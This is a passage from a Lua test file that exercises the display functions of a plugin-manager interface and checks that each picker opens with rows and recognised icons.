      UI.show_profile({ setup_ms = 12, checkout_checks_ms = 3.5, plugins = {} })
      assert_eq(picks[#picks].items[1].subtitle, "0 loaded plugin(s) · 3.50ms in checkout checks")
      UI.show_clean_result({ dry_run = true, removed = { "a" }, failed = { { name = "b", error = "x" } } })
      UI.show_clean_result({})
      UI.show_log()
      UI.show_log("fine")
      UI.show_report("Nothing", {})
      UI.show_started("Plugins: Sync", { started = true, id = "1-1-1", log = "/x/output.log" })
      UI.show_started("Plugins: Sync", { started = false, error = "no CLI" })
      UI.show_shell_snippets()
      UI.show_shell_files("nope")
      assert_true(#picks >= 28, "every picker opened: " .. #picks)
      for _, p in ipairs(picks) do
        assert_true(#p.items > 0, p.title .. " has rows")
        for _, item in ipairs(p.items) do
          assert_true(
            known[item.icon],
            "icon " .. tostring(item.icon) .. " of `" .. tostring(item.title) .. "` in " .. p.title
          )
        end
      end
    end)
    Manage.status, Manage.log, Job.last = saved[1], saved[2], saved[3]
    assert_true(ok, err)
  end)
end)

T.finish()
